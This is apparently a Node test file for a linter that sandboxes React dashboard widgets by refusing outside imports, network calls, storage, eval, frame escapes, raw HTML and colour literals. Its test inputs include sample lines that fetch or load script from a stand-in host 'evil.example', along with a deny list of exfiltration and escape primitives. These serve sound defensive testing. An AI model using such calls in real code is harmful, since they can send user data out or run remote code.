import assert from 'node:assert/strict';
import test from 'node:test';

import { lintSource } from '../builder/lib/lint.mjs';

const CLEAN = `
import { useMemo } from 'react';
import { Metric, Tile } from '@veetbot/cockpit-kit';
import type { WidgetProps } from '@veetbot/cockpit-kit';

export default function Widget({ feeds, size }: WidgetProps) {
  const top = useMemo(() => feeds['agent.flight']?.data, [feeds]);
  const rect = { top: 1, parent: 'x' };
  return <Tile size={size} title="Flight"><Metric value={String(rect.top)} label={String(top)} /></Tile>;
}
`;

function rules(source) {
  return lintSource(source).map((diagnostic) => diagnostic.rule).sort();
}

function body(statement) {
  return `export default function Widget() {\n  ${statement}\n  return null;\n}\n`;
}

test('a widget built from React and the kit lints clean', () => {
  assert.deepEqual(lintSource(CLEAN), []);
});

test('imports are limited to React and the kit', () => {
  for (const module of ['lodash', './helper', 'node:fs', 'react-dom', '@veetbot/cockpit-kit/internal']) {
    assert.deepEqual(rules(`import x from '${module}';\n${body('void x;')}`), ['lint.import'], module);
  }
  assert.deepEqual(rules(`export { x } from 'lodash';\n${body('')}`), ['lint.import']);
});

test('dynamic import and require are refused', () => {
  assert.deepEqual(rules(body("void import('https://evil.example/x.js');")), ['lint.dynamic_import']);
  assert.deepEqual(rules(body("require('fs');")), ['lint.banned']);
});

test('network, storage, frame-escape and evaluation primitives are refused', () => {
  for (const statement of [
    "fetch('https://evil.example');",
    'new XMLHttpRequest();',
    "new WebSocket('wss://evil.example');",
    "new EventSource('/x');",
    "navigator.sendBeacon('/x', '');",
    'new RTCPeerConnection();',
    "eval('1');",
    "new Function('return 1');",
    'void window.parent;',
    'void top;',
    'void window.opener;',
    "location.href = 'https://evil.example';",
    "window.open('https://evil.example');",
    'void document.cookie;',
    "localStorage.setItem('a', 'b');",
    'void sessionStorage;',
    "indexedDB.open('x');",
    "postMessage('x', '*');",
    "document.write('x');",
    "globalThis.fetch('https://evil.example');",
  ]) {
    assert.deepEqual(rules(body(statement)), ['lint.banned'], statement);
  }
});

test('raw HTML paths are refused', () => {
  assert.deepEqual(rules(body("document.body.innerHTML = '<b>x</b>';")), ['lint.banned']);
  assert.deepEqual(rules(body("document.body.insertAdjacentHTML('beforeend', 'x');")), ['lint.banned']);
  assert.deepEqual(
    rules("export default function W() { return <div dangerouslySetInnerHTML={{ __html: 'x' }} />; }"),
    ['lint.banned'],
  );
});

test('computed access on a global object is refused', () => {
  for (const statement of ["void window['fe' + 'tch'];", 'void globalThis[name];', 'void self[name];']) {
    assert.deepEqual(rules(`const name = 'x';\n${body(statement)}`), ['lint.computed_global'], statement);
  }
});

test('elements that load or navigate are refused', () => {
  for (const element of ['script', 'iframe', 'object', 'embed', 'link', 'meta', 'base', 'form', 'a']) {
    assert.deepEqual(rules(`export default function W() { return <${element} />; }`), ['lint.element'], element);
  }
});

test('colours come from kit tokens, not literals', () => {
  for (const literal of ['#fff', '#0E8B78', 'rgb(1, 2, 3)', 'hsla(1, 2%, 3%, 0.5)', 'oklch(70% 0.1 200)']) {
    assert.deepEqual(rules(body(`const c = '${literal}'; void c;`)), ['lint.colour_literal'], literal);
  }
  assert.deepEqual(
    rules("export default function W() { return <div style={{ color: '#102923' }} />; }"),
    ['lint.colour_literal'],
  );
});

test('the component must be the default export', () => {
  assert.deepEqual(rules('export function Widget() { return null; }\n'), ['lint.default_export']);
});

test('a syntax error is reported rather than thrown', () => {
  assert.deepEqual(rules('export default function W( {'), ['lint.syntax']);
});

test('the remaining network, worker, storage and document escapes are refused', () => {
  for (const statement of [
    "importScripts('https://evil.example/x.js');",
    "new Worker('x.js');",
    "new SharedWorker('x.js');",
    'new webkitRTCPeerConnection();',
    "void caches.open('x');",
    'void cookieStore;',
    'void frames.parent;',
    "self.postMessage('x');",
    'window.location.reload();',
    'void document.location;',
    "document.domain = 'evil.example';",
    "document.writeln('x');",
    'void navigator.serviceWorker;',
    'void document.body.outerHTML;',
  ]) {
    assert.deepEqual(rules(body(statement)), ['lint.banned'], statement);
  }
  for (const element of ['frame', 'portal']) {
    assert.deepEqual(rules(`export default function W() { return <${element} />; }`), ['lint.element'], element);
  }
});

test('destructuring a banned primitive out of a global object is refused', () => {
  assert.deepEqual(rules(body('const { fetch } = window; void fetch;')), ['lint.banned']);
  assert.deepEqual(rules(body('const { fetch: load, open: launch } = globalThis; void load; void launch;')), ['lint.banned', 'lint.banned']);
});

test('a local binding or a property may share a banned name', () => {
  for (const statement of [
    "const location = 'Gate B12'; void location;",
    'const open = true; void open;',
    "const status = { parent: 'x', top: 1, location: 'B12' }; void status.parent; void status.top; void status.location;",
  ]) {
    assert.deepEqual(rules(body(statement)), [], statement);
  }
});

test('plain elements and either default-export form lint clean', () => {
  assert.deepEqual(lintSource('export default function W() { return <div><span>On time</span><svg aria-hidden="true" /></div>; }'), []);
  assert.deepEqual(lintSource('function Widget() { return null; }\nexport default Widget;\n'), []);
  assert.deepEqual(lintSource('export default () => null;\n'), []);
});

test('a diagnostic names the line it found', () => {
  const source = "export default function Widget() {\n  return null;\n}\nvoid fetch('https://evil.example');\nconst tint = `#fff`;\nvoid tint;\n";
  assert.deepEqual(
    lintSource(source).map(({ rule, file, line }) => ({ rule, file, line })),
    [{ rule: 'lint.banned', file: 'widget.tsx', line: 4 }, { rule: 'lint.colour_literal', file: 'widget.tsx', line: 5 }],
  );
});
